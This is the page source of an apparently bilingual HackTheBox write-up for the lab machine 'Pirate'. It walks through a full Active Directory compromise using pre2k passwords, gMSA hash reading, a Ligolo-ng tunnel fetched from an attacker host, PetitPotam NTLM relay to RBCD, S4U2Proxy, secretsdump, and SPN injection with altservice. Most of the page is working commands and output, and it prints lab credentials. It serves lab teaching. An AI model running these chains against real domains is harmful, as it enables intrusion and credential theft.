import { Terminal, Key, Database, Shield, Network, Users, Lock } from "lucide-react";
import { PageHeader } from "@/components/PageHeader";
import { SpoilerWrapper } from "@/components/SpoilerWrapper";

import { T } from "@/components/T";
function CodeBlock({
  children,
  title,
  result,
}: {
  children: string;
  title?: React.ReactNode;
  result?: boolean;
}) {
  const label = result ? <T fr="Résultat" en="Output" /> : title;
  return (
    <div className="my-4">
      {label && (
        <p className={`mb-1 text-xs font-mono ${result ? "text-primary" : "text-muted-foreground"}`}>
          {label}
        </p>
      )}
      <pre className="overflow-x-auto rounded-lg border border-border bg-card p-4 font-mono text-sm text-muted-foreground">
        <code className="whitespace-pre">{children}</code>
      </pre>
    </div>
  );
}

export const metadata = {
  title: "Pirate | Writeup HTB | 0xbbuddha",
  description:
    "Writeup de la machine Pirate (HackTheBox, Hard, Windows). Chaîne AD complète : Pre2k, gMSA, RBCD via NTLM relay, S4U2Proxy et WriteSPN altservice vers DC01.",
};

export default function WriteupPiratePage() {
  return (
    <div className="mx-auto max-w-4xl px-4 py-8 sm:px-6 lg:px-10 lg:py-10">
      <PageHeader
        eyebrow="Writeup"
        title="Pirate"
        description={<T fr="Machine Windows Active Directory Hard. Cinq techniques AD enchaînées sans CVE : legacy machine account, gMSA overpermissioning, NTLM relay vers RBCD, délégation contrainte avec transition de protocole, et injection de SPN pour pivoter jusqu&apos;au DC." en="Hard Windows Active Directory machine. Five AD techniques chained without a single CVE: a legacy machine account, gMSA over-permissioning, NTLM relay to RBCD, constrained delegation with protocol transition, and SPN injection to pivot all the way to the DC." />}
        breadcrumbs={[
          { label: "README", href: "/" },
          { label: "Writeups", href: "/writeups" },
          { label: "Pirate" },
        ]}
        stats={[
          { label: <T fr="Plateforme" en="Platform" />, value: "HackTheBox" },
          { label: <T fr="Difficulté" en="Difficulty" />, value: "Hard" },
          { label: "OS", value: "Windows" },
          { label: "Date", value: "2026-05-10" },
        ]}
        logo={{ src: "/htb-pirate.png", alt: "Pirate HTB machine avatar" }}
      />

      <SpoilerWrapper
        machineName="Pirate"
        unlockCodeHash="3093215ced29374daf8f02b59b648698a7513b5afdf827ee0a3d06959b9d8b0b"
      >
      <article className="mt-8 space-y-10">

        {/* ── 1. RECONNAISSANCE ─────────────────────────────────────────── */}
        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Terminal className="size-5 text-primary" />
            1. Reconnaissance
          </>} en={<><Terminal className="size-5 text-primary" /> 1. Reconnaissance</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>
            Le scan révèle un contrôleur de domaine classique : DNS, Kerberos, LDAP, SMB, WinRM.
            Le certificat SSL confirme <strong>DC01.pirate.htb</strong>. SMB signing est activé, pas de relay SMB direct possible, il faudra cibler <strong>LDAPS</strong>.
            Je note aussi que la machine est joignable directement sur <code className="rounded bg-muted px-1">10.129.51.233</code> et qu&apos;un réseau interne <strong>192.168.100.0/24</strong> est accessible depuis le DC.
          </>} en={<>The scan shows a classic domain controller: DNS, Kerberos, LDAP, SMB, WinRM. The SSL certificate confirms <strong>DC01.pirate.htb</strong>. SMB signing is on, so no direct SMB relay: we&apos;ll have to target <strong>LDAPS</strong>. I also note that the machine is reachable directly at <code className="rounded bg-muted px-1">10.129.51.233</code> and that an internal network <strong>192.168.100.0/24</strong> is reachable from the DC.</>} /></p>
          <CodeBlock title={<T fr="Commande" en="Command" />}>
{`nmap -Pn -sV -p 53,80,88,135,139,389,443,445,464,593,636,3268,3269,5985 10.129.51.233`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos
135/tcp  open  msrpc         Microsoft Windows RPC
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: pirate.htb)
445/tcp  open  microsoft-ds?
636/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (WinRM)`}
          </CodeBlock>
          <p className="mt-2 text-muted-foreground"><T fr={<>
            Énumération RID avec les credentials de départ pour cartographier les comptes du domaine.
          </>} en={<>RID enumeration with the starting credentials to map the domain accounts.</>} /></p>
          <CodeBlock title={<T fr="Commande" en="Command" />}>
{`nxc smb 10.129.51.233 -u pentest -p 'p3nt3st2025!&' --rid-brute 2>/dev/null | grep SidTypeUser`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat (extrait)" en="Output (excerpt)" />} result>
{`SMB  DC01  500: PIRATE\Administrator (SidTypeUser)
SMB  DC01  502: PIRATE\krbtgt        (SidTypeUser)
SMB  DC01  1103: PIRATE\MS01$        (SidTypeUser)
SMB  DC01  1104: PIRATE\a.white      (SidTypeUser)
SMB  DC01  1106: PIRATE\a.white_adm  (SidTypeUser)`}
          </CodeBlock>
          <p className="mt-2 text-muted-foreground"><T fr={<>
            Je repère deux comptes gMSA inaccessibles avec <strong>pentest</strong>, et surtout le compte machine <strong>MS01$</strong>, j&apos;y reviendrai.
          </>} en={<>I spot two gMSA accounts out of reach for <strong>pentest</strong>, and above all the machine account <strong>MS01$</strong>. I&apos;ll come back to it.</>} /></p>
          <CodeBlock title={<T fr="Commande" en="Command" />}>
{`nxc ldap 10.129.51.233 -u pentest -p 'p3nt3st2025!&' --gmsa`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`LDAP  DC01  [*] Getting GMSA Passwords
LDAP  DC01  Account: gMSA_ADCS_prod$  NTLM: <no read permissions>  PrincipalsAllowedToReadPassword: Domain Secure Servers
LDAP  DC01  Account: gMSA_ADFS_prod$  NTLM: <no read permissions>  PrincipalsAllowedToReadPassword: Domain Secure Servers`}
          </CodeBlock>
        </section>

        {/* ── 2. PRE2K ──────────────────────────────────────────────────── */}
        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Key className="size-5 text-primary" />
            2. Pre2k : MS01$ avec son propre nom comme mot de passe
          </>} en={<><Key className="size-5 text-primary" /> 2. Pre2k: MS01$ with its own name as password</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>
            Avant Windows 2000, les machines jointes au domaine recevaient automatiquement leur hostname en minuscules comme mot de passe de compte machine. Ce comportement legacy persiste si personne n&apos;a jamais forcé la rotation.
            L&apos;outil <strong>pre2k</strong> teste ça automatiquement sur tous les comptes machines du domaine.
          </>} en={<>Before Windows 2000, machines joined to the domain automatically got their lowercase hostname as the machine account password. This legacy behaviour sticks around if nobody ever forced a rotation. The <strong>pre2k</strong> tool tests it automatically on every machine account in the domain.</>} /></p>
          <CodeBlock title={<T fr="Commande" en="Command" />}>
{`nxc ldap pirate.htb -u 'pentest' -p 'p3nt3st2025!&' -M pre2k`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`LDAP   DC01  [+] pirate.htb\pentest:p3nt3st2025!&
PRE2K  DC01  Pre-created computer account: MS01$
PRE2K  DC01  Pre-created computer account: EXCH01$
PRE2K  DC01  [+] Found 2 pre-created computer accounts.
PRE2K  DC01  [+] Successfully obtained TGT for ms01@pirate.htb
PRE2K  DC01  [+] Successfully obtained TGT for exch01@pirate.htb`}
          </CodeBlock>
          <p className="mt-2 text-muted-foreground"><T fr={<>
            <strong>MS01$</strong> a toujours <code className="rounded bg-muted px-1">ms01</code> comme mot de passe. C&apos;est un compte machine valide avec lequel je peux m&apos;authentifier sur le domaine, et donc lire les hashes gMSA.
          </>} en={<><strong>MS01$</strong> still has <code className="rounded bg-muted px-1">ms01</code> as its password. It&apos;s a valid machine account I can authenticate to the domain with, and so read the gMSA hashes.</>} /></p>
        </section>

        {/* ── 3. gMSA ───────────────────────────────────────────────────── */}
        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Database className="size-5 text-primary" />
            3. Extraction des hashes gMSA
          </>} en={<><Database className="size-5 text-primary" /> 3. Extracting the gMSA hashes</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>
            Les Group Managed Service Accounts ont leurs mots de passe gérés automatiquement par l&apos;AD. Mais
            l&apos;ACL <strong>PrincipalsAllowedToReadPassword</strong> contrôle qui peut lire ces hashes : ici c&apos;est le groupe <strong>Domain Secure Servers</strong>, dont <strong>MS01$</strong> est membre.
            J&apos;utilise son TGT Kerberos pour interroger LDAP avec les bons droits.
          </>} en={<>Group Managed Service Accounts have their passwords managed automatically by AD. But the <strong>PrincipalsAllowedToReadPassword</strong> ACL controls who can read those hashes: here it&apos;s the <strong>Domain Secure Servers</strong> group, and <strong>MS01$</strong> is a member. I use its Kerberos TGT to query LDAP with the right privileges.</>} /></p>
          <CodeBlock title={<T fr="Commande" en="Command" />}>
{`getTGT.py pirate.htb/'MS01$:ms01' -dc-ip 10.129.51.233
KRB5CCNAME=MS01$.ccache nxc ldap 10.129.51.233 --use-kcache --gmsa`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`LDAP  DC01  [+] PIRATE.HTB\MS01$ from ccache
LDAP  DC01  [*] Getting GMSA Passwords
LDAP  DC01  Account: gMSA_ADCS_prod$  NTLM: 2b8849da91d5206b9d1d1dcb44467089  PrincipalsAllowedToReadPassword: Domain Secure Servers
LDAP  DC01  Account: gMSA_ADFS_prod$  NTLM: 76754c94319e3a7dc07ba09aa79028ee  PrincipalsAllowedToReadPassword: Domain Secure Servers`}
          </CodeBlock>
          <p className="mt-2 text-muted-foreground"><T fr={<>
            Je vérifie lequel des deux comptes donne accès à DC01 via WinRM.
          </>} en={<>I check which of the two accounts gives WinRM access to DC01.</>} /></p>
          <CodeBlock title={<T fr="Commande" en="Command" />}>
{`nxc winrm 10.129.51.233 -u 'gMSA_ADCS_prod$' -H '2b8849da91d5206b9d1d1dcb44467089'`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`WINRM  DC01  [+] pirate.htb\gMSA_ADCS_prod$:2b8849da91d5206b9d1d1dcb44467089 (Pwn3d!)`}
          </CodeBlock>
        </section>

        {/* ── 4. LIGOLO ─────────────────────────────────────────────────── */}
        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Network className="size-5 text-primary" />
            4. Foothold DC01 + pivot Ligolo-ng vers 192.168.100.0/24
          </>} en={<><Network className="size-5 text-primary" /> 4. DC01 foothold + Ligolo-ng pivot to 192.168.100.0/24</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>
            DC01 a une deuxième interface sur le réseau interne <strong>192.168.100.0/24</strong> où se trouve <strong>WEB01</strong> (192.168.100.2).
            Je déploie <strong>Ligolo-ng v0.8.3</strong> : un agent Windows sur DC01 qui crée un tunnel L3 transparent vers mon proxy. Une fois la route injectée, WEB01 est accessible directement comme si j&apos;étais sur le même segment.
          </>} en={<>DC01 has a second interface on the internal network <strong>192.168.100.0/24</strong>, where <strong>WEB01</strong> (192.168.100.2) lives. I deploy <strong>Ligolo-ng v0.8.3</strong>: a Windows agent on DC01 that creates a transparent L3 tunnel to my proxy. Once the route is added, WEB01 is reachable directly, as if I were on the same segment.</>} /></p>
          <CodeBlock title="Setup interface TUN (sudo)">
{`sudo ip tuntap add user $USER mode tun ligolo
sudo ip link set ligolo up
sudo ip route add 192.168.100.0/24 dev ligolo`}
          </CodeBlock>
          <CodeBlock title={<T fr="Démarrage proxy Ligolo-ng" en="Starting the Ligolo-ng proxy" />}>
{`/tools/ligolo-ng/proxy -selfcert -laddr 0.0.0.0:11601 -daemon`}
          </CodeBlock>
          <CodeBlock title={<T fr="DC01 via WinRM : téléchargement et démarrage agent" en="DC01 over WinRM: downloading and starting the agent" />}>
{`# Upload
Invoke-WebRequest "http://$ATTACKER_IP:8000/agent.exe" -OutFile "C:\Windows\Temp\ligolo-agent.exe" -UseBasicParsing

# Connexion au proxy
Start-Process -NoNewWindow "C:\Windows\Temp\ligolo-agent.exe" "-connect $ATTACKER_IP:11601 -ignore-cert -retry"`}
          </CodeBlock>
          <CodeBlock title={<T fr="Log proxy (connexion confirmée)" en="Proxy log (connection confirmed)" />} result>
{`[INFO] Agent joined. id=00155d0bd000 name="PIRATE\\gMSA_ADCS_prod$@DC01"
[INFO] Starting autobind session: 00155d0bd000 on interface ligolo
[INFO] Starting tunnel to PIRATE\\gMSA_ADCS_prod$@DC01`}
          </CodeBlock>
          <CodeBlock title={<T fr="Test connectivité WEB01" en="Testing connectivity to WEB01" />}>
{`ping -c 2 192.168.100.2`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`64 bytes from 192.168.100.2: icmp_seq=1 ttl=64 time=90 ms
64 bytes from 192.168.100.2: icmp_seq=2 ttl=64 time=100 ms`}
          </CodeBlock>
          <p className="mt-2 text-muted-foreground"><T fr={<>
            WEB01 est joignable. Je confirme que <strong>gMSA_ADFS_prod$</strong> a accès WinRM dessus.
          </>} en={<>WEB01 is reachable. I confirm that <strong>gMSA_ADFS_prod$</strong> has WinRM access to it.</>} /></p>
          <CodeBlock title={<T fr="Commande" en="Command" />}>
{`nxc winrm 192.168.100.2 -u 'gMSA_ADFS_prod$' -H '76754c94319e3a7dc07ba09aa79028ee'`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`WINRM  WEB01  [+] pirate.htb\gMSA_ADFS_prod$:76754c94319e3a7dc07ba09aa79028ee (Pwn3d!)`}
          </CodeBlock>
        </section>

        {/* ── 5. RBCD ───────────────────────────────────────────────────── */}
        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Shield className="size-5 text-primary" />
            5. RBCD via NTLM relay : MS01$ délégué sur WEB01$
          </>} en={<><Shield className="size-5 text-primary" /> 5. RBCD through NTLM relay: MS01$ delegated on WEB01$</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>
            Le plan : forcer <strong>WEB01</strong> à s&apos;authentifier vers ma machine via <strong>PetitPotam</strong> (MS-EFSRPC),
            relayer cette auth vers <strong>LDAPS</strong> sur DC01, et écrire l&apos;attribut
            <code className="rounded bg-muted px-1 mx-1">msDS-AllowedToActOnBehalfOfOtherIdentity</code> sur WEB01$ pour y inscrire <strong>MS01$</strong>.
            Comme SMB signing est activé sur DC01, je cible LDAPS et non SMB.
            Le flag <code className="rounded bg-muted px-1">--remove-mic</code> est nécessaire car WEB01 demande la signature NTLM.
          </>} en={<>The plan: force <strong>WEB01</strong> to authenticate to my machine with <strong>PetitPotam</strong> (MS-EFSRPC), relay that auth to <strong>LDAPS</strong> on DC01, and write the <code className="rounded bg-muted px-1 mx-1">msDS-AllowedToActOnBehalfOfOtherIdentity</code> attribute on WEB01$ to add <strong>MS01$</strong> to it. Since SMB signing is on for DC01, I target LDAPS, not SMB. The <code className="rounded bg-muted px-1">--remove-mic</code> flag is needed because WEB01 asks for NTLM signing.</>} /></p>
          <CodeBlock title="ntlmrelayx (sudo, port 445)">
{`sudo ntlmrelayx.py -t ldaps://10.129.51.233 \\
  --delegate-access --escalate-user 'MS01$' \\
  -smb2support --remove-mic`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat (serveurs démarrés)" en="Output (servers started)" />} result>
{`[*] Setting up SMB Server on port 445
[*] Setting up HTTP Server on port 80
[*] Servers started, waiting for connections`}
          </CodeBlock>
          <CodeBlock title="PetitPotam : coercion vers notre IP">
{`python3 PetitPotam.py \\
  -u 'gMSA_ADCS_prod$' -hashes ':2b8849da91d5206b9d1d1dcb44467089' \\
  -d pirate.htb \\
  $ATTACKER_IP 192.168.100.2`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat PetitPotam" en="PetitPotam output" />} result>
{`[+] Connected!
[+] Successfully bound!
[+] Got expected ERROR_BAD_NETPATH exception!!
[+] Attack worked!`}
          </CodeBlock>
          <CodeBlock title="ntlmrelayx (terminal sudo)" result>
{`[*] Authenticating against ldaps://10.129.51.233 as PIRATE/WEB01$ SUCCEED
[*] Delegation rights modified successfully!
[*] MS01$ can now impersonate users on WEB01$ via S4U2Proxy`}
          </CodeBlock>
          <CodeBlock title={<T fr="Vérification LDAP" en="LDAP check" />}>
{`bloodyAD -u pentest -p 'p3nt3st2025!&' -d pirate.htb --host 10.129.51.233 \\
  get object "WEB01$" --attr msDS-AllowedToActOnBehalfOfOtherIdentity`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`msDS-AllowedToActOnBehalfOfOtherIdentity: O:S-1-5-32-544D:(A;;0xf01ff;;;S-1-5-21-...-4102)
# SID → MS01$`}
          </CodeBlock>
        </section>

        {/* ── 6. S4U2PROXY WEB01 ────────────────────────────────────────── */}
        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Key className="size-5 text-primary" />
            6. S4U2Proxy : ticket Administrator pour WEB01
          </>} en={<><Key className="size-5 text-primary" /> 6. S4U2Proxy: an Administrator ticket for WEB01</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>
            Grâce au RBCD, <strong>MS01$</strong> peut demander un service ticket au nom de n&apos;importe qui sur WEB01.
            J&apos;enchaîne S4U2Self (MS01$ obtient un ticket pour lui-même en tant qu&apos;Administrator) puis S4U2Proxy
            (MS01$ présente ce ticket pour demander <strong>cifs/WEB01.pirate.htb</strong> en tant qu&apos;Administrator).
            Le résultat est un ccache que je passe directement à <code className="rounded bg-muted px-1">secretsdump</code>.
          </>} en={<>Thanks to RBCD, <strong>MS01$</strong> can ask for a service ticket on WEB01 on behalf of anyone. I chain S4U2Self (MS01$ gets a ticket for itself as Administrator) and then S4U2Proxy (MS01$ presents that ticket to ask for <strong>cifs/WEB01.pirate.htb</strong> as Administrator). The result is a ccache I pass straight to <code className="rounded bg-muted px-1">secretsdump</code>.</>} /></p>
          <CodeBlock title={<T fr="Commande" en="Command" />}>
{`getTGT.py pirate.htb/'MS01$:ms01' -dc-ip 10.129.51.233

KRB5CCNAME=MS01$.ccache getST.py pirate.htb/'MS01$' \\
  -spn 'cifs/WEB01.pirate.htb' \\
  -impersonate Administrator \\
  -dc-ip 10.129.51.233 -k -no-pass`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`[*] Impersonating Administrator
[*] Requesting S4U2self
[*] Requesting S4U2Proxy
[*] Saving ticket in Administrator@cifs_WEB01.pirate.htb@PIRATE.HTB.ccache`}
          </CodeBlock>
        </section>

        {/* ── 7. SECRETSDUMP + USER.TXT ─────────────────────────────────── */}
        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Database className="size-5 text-primary" />
            7. secretsdump WEB01 : LSA DefaultPassword + user.txt
          </>} en={<><Database className="size-5 text-primary" /> 7. secretsdump on WEB01: LSA DefaultPassword + user.txt</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>
            J&apos;utilise le ticket pour dumper WEB01 via le Remote Registry. La vraie trouvaille est dans les
            <strong> LSA Secrets</strong> : une entrée <code className="rounded bg-muted px-1">DefaultPassword</code> laissée par une configuration d&apos;autologon : le mot de passe de <strong>a.white</strong> en clair.
          </>} en={<>I use the ticket to dump WEB01 through Remote Registry. The real find is in the <strong> LSA Secrets</strong>: a <code className="rounded bg-muted px-1">DefaultPassword</code> entry left by an autologon setup, which is <strong>a.white</strong>&apos;s password in cleartext.</>} /></p>
          <CodeBlock title={<T fr="Commande" en="Command" />}>
{`export KRB5CCNAME=Administrator@cifs_WEB01.pirate.htb@PIRATE.HTB.ccache
secretsdump.py -k -no-pass -target-ip 192.168.100.2 WEB01.pirate.htb`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat (extrait)" en="Output (excerpt)" />} result>
{`[*] Target system bootKey: 0x342dfe90cc4061078b79f011cd08f931
[*] Dumping local SAM hashes
Administrator:500:aad3b435b51404eeaad3b435b51404ee:b1aac1584c2ea8ed0a9429684e4fc3e5:::
[*] Dumping LSA Secrets
[*] DefaultPassword
PIRATE\a.white:E2nvAOKSz5Xz2MJu`}
          </CodeBlock>
          <CodeBlock title="Lecture user.txt">
{`nxc smb 192.168.100.2 -k --use-kcache -x 'type C:\\Users\\a.white\\Desktop\\user.txt'`}
          </CodeBlock>
          <CodeBlock title="user.txt" result>
{`REDACTED`}
          </CodeBlock>
        </section>

        {/* ── 8. FORCECHANGEPASSWORD ────────────────────────────────────── */}
        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Users className="size-5 text-primary" />
            8. ForceChangePassword : a.white vers a.white_adm
          </>} en={<><Users className="size-5 text-primary" /> 8. ForceChangePassword: a.white to a.white_adm</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>
            BloodHound révèle que <strong>a.white</strong> a le droit <code className="rounded bg-muted px-1">ForceChangePassword</code> sur
            <strong> a.white_adm</strong>. Ce compte admin dispose lui d&apos;une délégation contrainte avec transition de protocole vers <code className="rounded bg-muted px-1">HTTP/WEB01</code>, notre prochain levier.
            Je change son mot de passe directement via LDAP sans connaître l&apos;ancien.
          </>} en={<>BloodHound shows that <strong>a.white</strong> has <code className="rounded bg-muted px-1">ForceChangePassword</code> on <strong> a.white_adm</strong>. That admin account has constrained delegation with protocol transition to <code className="rounded bg-muted px-1">HTTP/WEB01</code>, our next lever. I change its password directly over LDAP without knowing the old one.</>} /></p>
          <CodeBlock title={<T fr="Commande" en="Command" />}>
{`bloodyAD -u 'a.white' -p 'E2nvAOKSz5Xz2MJu' -d pirate.htb --host 10.129.51.233 \\
  set password 'a.white_adm' 'Password123!'`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`[+] Password changed successfully!`}
          </CodeBlock>
          <CodeBlock title={<T fr="Vérification de la délégation" en="Checking the delegation" />}>
{`findDelegation.py pirate.htb/'a.white_adm:Password123!' -dc-ip 10.129.51.233`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`AccountName  AccountType  DelegationType                      DelegationRightsTo
a.white_adm  Person       Constrained w/ Protocol Transition  http/WEB01.pirate.htb
a.white_adm  Person       Constrained w/ Protocol Transition  HTTP/WEB01`}
          </CodeBlock>
        </section>

        {/* ── 9. SPN INJECTION ──────────────────────────────────────────── */}
        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Key className="size-5 text-primary" />
            9. SPN Injection : déplacer HTTP/WEB01 de WEB01$ vers DC01$
          </>} en={<><Key className="size-5 text-primary" /> 9. SPN injection: moving HTTP/WEB01 from WEB01$ to DC01$</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>
            Voilà la partie subtile. Quand <strong>a.white_adm</strong> fait S4U2Proxy pour <code className="rounded bg-muted px-1">HTTP/WEB01.pirate.htb</code>,
            le KDC chiffre le service ticket avec la clé du compte qui <em>possède</em> ce SPN.
            Si le SPN est sur <strong>WEB01$</strong>, le ticket est chiffré avec sa clé, inutilisable sur DC01.
            Si je déplace le SPN vers <strong>DC01$</strong>, le ticket est chiffré avec la clé de DC01$, et
            le flag <code className="rounded bg-muted px-1">-altservice CIFS/DC01</code> peut réécrire le nom de service sans invalider le chiffrement.
          </>} en={<>Here&apos;s the subtle part. When <strong>a.white_adm</strong> does S4U2Proxy for <code className="rounded bg-muted px-1">HTTP/WEB01.pirate.htb</code>, the KDC encrypts the service ticket with the key of the account that <em>owns</em> that SPN. If the SPN is on <strong>WEB01$</strong>, the ticket is encrypted with its key and useless on DC01. If I move the SPN to <strong>DC01$</strong>, the ticket is encrypted with DC01$&apos;s key, and the <code className="rounded bg-muted px-1">-altservice CIFS/DC01</code> flag can rewrite the service name without breaking the encryption.</>} /></p>
          <p className="mt-2 text-muted-foreground"><T fr={<>
            <strong>a.white_adm</strong> a le droit <code className="rounded bg-muted px-1">WriteSPN</code> sur DC01$ (via le groupe IT). Je commence par vider les SPNs de WEB01$ pour lever la contrainte d&apos;unicité forest-wide, puis j&apos;injecte sur DC01$.
          </>} en={<><strong>a.white_adm</strong> has <code className="rounded bg-muted px-1">WriteSPN</code> on DC01$ (through the IT group). I first clear WEB01$&apos;s SPNs to lift the forest-wide uniqueness constraint, then inject on DC01$.</>} /></p>
          <CodeBlock title={<T fr="État initial de WEB01$" en="Initial state of WEB01$" />}>
{`bloodyAD -u 'a.white_adm' -p 'Password123!' -d pirate.htb --host 10.129.51.233 \\
  get object "WEB01$" --attr servicePrincipalName`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`servicePrincipalName: tapinego/WEB01; WSMAN/WEB01; HOST/WEB01; TERMSRV/WEB01; HTTP/WEB01; HTTP/WEB01.pirate.htb; ...`}
          </CodeBlock>
          <CodeBlock title={<T fr="Suppression de tous les SPNs sur WEB01$" en="Removing every SPN on WEB01$" />}>
{`bloodyAD -u 'a.white_adm' -p 'Password123!' -d pirate.htb --host 10.129.51.233 \\
  set object 'WEB01$' servicePrincipalName`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`[+] WEB01$'s servicePrincipalName has been updated`}
          </CodeBlock>
          <CodeBlock title={<T fr="Injection de HTTP/WEB01 sur DC01$" en="Injecting HTTP/WEB01 on DC01$" />}>
{`bloodyAD -u 'a.white_adm' -p 'Password123!' -d pirate.htb --host 10.129.51.233 \\
  set object 'DC01$' servicePrincipalName \\
  -v 'HTTP/WEB01' -v 'HTTP/WEB01.pirate.htb'`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`[+] DC01$'s servicePrincipalName has been updated`}
          </CodeBlock>
          <CodeBlock title={<T fr="Vérification" en="Check" />}>
{`bloodyAD -u 'a.white_adm' -p 'Password123!' -d pirate.htb --host 10.129.51.233 \\
  get object "DC01$" --attr servicePrincipalName | grep HTTP`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`servicePrincipalName: HTTP/WEB01.pirate.htb; HTTP/WEB01`}
          </CodeBlock>
        </section>

        {/* ── 10. ALTSERVICE → DC01 ─────────────────────────────────────── */}
        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Shield className="size-5 text-primary" />
            10. S4U2Proxy + altservice : ticket Administrator CIFS/DC01
          </>} en={<><Shield className="size-5 text-primary" /> 10. S4U2Proxy + altservice: an Administrator CIFS/DC01 ticket</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>
            Je refais le S4U2Proxy depuis <strong>a.white_adm</strong> pour <code className="rounded bg-muted px-1">HTTP/WEB01.pirate.htb</code>.
            Cette fois le KDC chiffre avec la clé de <strong>DC01$</strong> (qui possède maintenant ce SPN).
            Impacket réécrit ensuite le <em>sname</em> du ticket de <code className="rounded bg-muted px-1">HTTP/WEB01</code> vers <code className="rounded bg-muted px-1">CIFS/DC01.pirate.htb</code> : le chiffrement reste valide car les deux SPNs appartiennent au même compte machine.
          </>} en={<>I redo the S4U2Proxy from <strong>a.white_adm</strong> for <code className="rounded bg-muted px-1">HTTP/WEB01.pirate.htb</code>. This time the KDC encrypts with <strong>DC01$</strong>&apos;s key (it now owns the SPN). Impacket then rewrites the ticket&apos;s <em>sname</em> from <code className="rounded bg-muted px-1">HTTP/WEB01</code> to <code className="rounded bg-muted px-1">CIFS/DC01.pirate.htb</code>: the encryption stays valid because both SPNs belong to the same machine account.</>} /></p>
          <CodeBlock title={<T fr="Commande" en="Command" />}>
{`getST.py \\
  -spn 'HTTP/WEB01.pirate.htb' \\
  -impersonate 'Administrator' \\
  'pirate.htb/a.white_adm:Password123!' \\
  -dc-ip 10.129.51.233 \\
  -altservice 'CIFS/DC01.pirate.htb'`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`[*] Getting TGT for user
[*] Impersonating Administrator
[*] Requesting S4U2self
[*] Requesting S4U2Proxy
[*] Changing service from HTTP/WEB01.pirate.htb@PIRATE.HTB to CIFS/DC01.pirate.htb@PIRATE.HTB
[*] Saving ticket in Administrator@CIFS_DC01.pirate.htb@PIRATE.HTB.ccache`}
          </CodeBlock>
        </section>

        {/* ── 11. ROOT.TXT ──────────────────────────────────────────────── */}
        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Lock className="size-5 text-primary" />
            11. root.txt
          </>} en={<><Lock className="size-5 text-primary" /> 11. root.txt</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>
            Le ticket CIFS/DC01 au nom d&apos;Administrator est présenté à DC01. SMB signing est géré nativement par Kerberos, pas de friction.
            Je suis Domain Admin.
          </>} en={<>The CIFS/DC01 ticket for Administrator is presented to DC01. Kerberos handles SMB signing natively, no friction. I&apos;m Domain Admin.</>} /></p>
          <CodeBlock title={<T fr="Commande" en="Command" />}>
{`export KRB5CCNAME=Administrator@CIFS_DC01.pirate.htb@PIRATE.HTB.ccache
nxc smb DC01.pirate.htb --use-kcache -x 'type C:\\Users\\Administrator\\Desktop\\root.txt'`}
          </CodeBlock>
          <CodeBlock title="root.txt" result>
{`REDACTED`}
          </CodeBlock>
        </section>

        {/* ── RECAP ─────────────────────────────────────────────────────── */}
        <section className="rounded-lg border border-border bg-card p-6">
          <h3 className="font-mono font-semibold text-primary"><T fr={<>Récap</>} en={<>Recap</>} /></h3>
          <ul className="mt-2 list-inside list-disc space-y-1 text-sm text-muted-foreground">
            <li><T fr={<><strong>Pre2k</strong> : MS01$ a toujours son hostname comme mot de passe → accès machine account</>} en={<><strong>Pre2k</strong>: MS01$ still has its hostname as password → machine account access</>} /></li>
